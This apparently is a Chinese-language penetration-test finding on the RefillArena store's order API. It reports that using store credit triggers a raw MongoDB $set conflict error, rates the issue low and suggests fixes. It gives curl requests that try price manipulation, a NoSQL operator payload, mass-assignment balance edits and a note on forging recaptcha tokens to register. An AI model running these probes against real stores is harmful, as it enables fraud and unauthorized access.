# RefillArena store-credit 抵扣链路判死：Mongo 原生 $set 冲突报错（负面情报 + 字段结构泄露）

> 结论先行：**store-credit 抵扣路径在这套实现上是死的，别再花预算。**
> 任意 `storeCreditUsd > 0` 都会让服务端在金额计算之前抛出 Mongo 原生错误。

## 一、一句话结论

`POST /api/orders/{gateway}` 在 `storeCreditUsd > 0` 时**一律** 400
`{"error":"Updating the path 'email' would create a conflict at 'email'"}`。
即服务端把请求体直接展开进 Mongo `$set` 更新，而 `email` 同时存在于顶层与内嵌 `user` 文档，
触发 MongoDB "would create a conflict at 'email'"。
⇒ ① 余额抵扣/零元下单在本站**完全不可用**（负面结论，最有价值）；
   ② 泄露原生 MongoDB 报错 ⇒ 确认更新实现方式与内嵌文档字段命名。

## 二、前置条件

- 一个可登录账号（可由同站 `POST /api/register` 伪造 recaptchaToken 获得）
- 该账号 store-credit 余额为 0（新注册即为此状态）
- 一个真实 productId（从 `/api/products` 或前端 chunk 取）

## 三、复现（判定矩阵）

```bash
B=https://<target>; JAR=jar.txt
BODY='{"cartItems":[{"productId":"<productId>","productValue":"<规格>","productQuantity":1,
  "productType":"fixed","amount":null}],"email":"<own@example.com>","affiliateCode":null,
  "referrer":null,"region":"WW","promoCode":null,"storeCreditUsd":0,
  "acceptedTerms":true,"termsVersion":"v1"}'

# 0) 基线：storeCreditUsd=0 → 正常建单
curl -sS --noproxy '*' -b $JAR -X POST "$B/api/orders/nowpayments" \
  -H 'Content-Type: application/json' -d "$BODY"
# → 200 {"message":"order created successfully","data":{
#      "payment_link":"https://nowpayments.io/payment/?iid=...","invoice_id":"...","order_id":"..."}}
#   /mix → 200 {"payment_link":"https://mixpay.me/code/..."}
#   /kucoin → 200 {"payment_link":"https://www.kucoin.com/pay/checkout?id=..."}

# 1) 决定性一发：storeCreditUsd 任意 >0（0.01 / 0.5 / 1.19 / 1.2 / 1.21 / 2 / 999 全同）
curl -sS --noproxy '*' -b $JAR -X POST "$B/api/orders/nowpayments" \
  -H 'Content-Type: application/json' \
  -d "${BODY/\"storeCreditUsd\":0/\"storeCreditUsd\":1.2}"
# → 400 {"error":"Updating the path 'email' would create a conflict at 'email'"}

# 2) 六网关全矩阵：store-credit / nowpayments / mix / gate / kucoin / coinbase —— 一律同错

# 3) 负数/对象型被余额校验先拦（说明符号有校验，且校验早于 Mongo 更新）
#    "storeCreditUsd":-1.2    → 400 {"error":"Your store credit does not cover this order."}
#    "storeCreditUsd":{"$gt":0} → 同上

# 4) 余额接口没有写入面
curl -sS --noproxy '*' -b $JAR -X PATCH "$B/api/user/store-credit?availableUsd=99999" \
  -H 'Content-Type: application/json' -d '{"availableUsd":99999,"points":99999}' -i | head -1
# → 405 (len=0)
curl -sS --noproxy '*' -b $JAR "$B/api/user/store-credit"
# → 与基线逐字节相同 {"availableUsd":0,...,"dailyRemainingUsd":100}
```

## 四、判据

| 观测 | 含义 |
|---|---|
| 余额 0 时正常建单（200 + payment_link） | 网关与会话有效，不是功能关闭 |
| 任意 `storeCreditUsd>0` → Mongo 原生 conflict 报错 | 抵扣分支必现崩溃，路径不可用（核心判据） |
| 负数/对象型 → `does not cover this order` | 金额符号校验在 Mongo 更新之前 |
| 余额接口全 405 + 查询参数无影响 | 无自助改余额面，不能靠 mass assignment 上分 |

## 五、失败时的常见原因

1. 无会话 → 401 `{"error":"Unauthorized"}`，别把「缺登录」当成网关关闭。
2. 报错文案随 Mongo 版本变化（如 `Cannot update 'email' and 'email' at the same time`）→
   仍是同一缺陷，看是否为服务端 400/500 且正文是 Mongo 原生 driver 文案。
3. productId 失效 → 400 商品不存在；先 `GET /api/products` 取真实 id 与规格值。
4. 某网关不返回该错误而是正常抵扣 → 该网关未走同一更新分支，需单独记录（本站在六网关上一致）。
5. 空车（cartItems 为空）→ 500 `{"error":"Something went wrong, please try again later"}`，
   这是另一条错误分支，不要与 conflict 混淆。

## 六、影响边界（定 low 的理由）

- **不构成零元/低价下单**：抵扣在到达金额计算前就崩溃，无法通过余额把总价压低。
- 实际危害 = ① 原生 MongoDB 错误暴露（技术栈确认 + 内嵌 user 文档字段命名泄露）；
  ② 业务功能不可用（可用性缺陷）。
- 修复方向：`$set` 前显式挑字段（白名单），禁止 `...req.body` 展开；或把内嵌 `user.email`
  与外层 `email` 改名去重。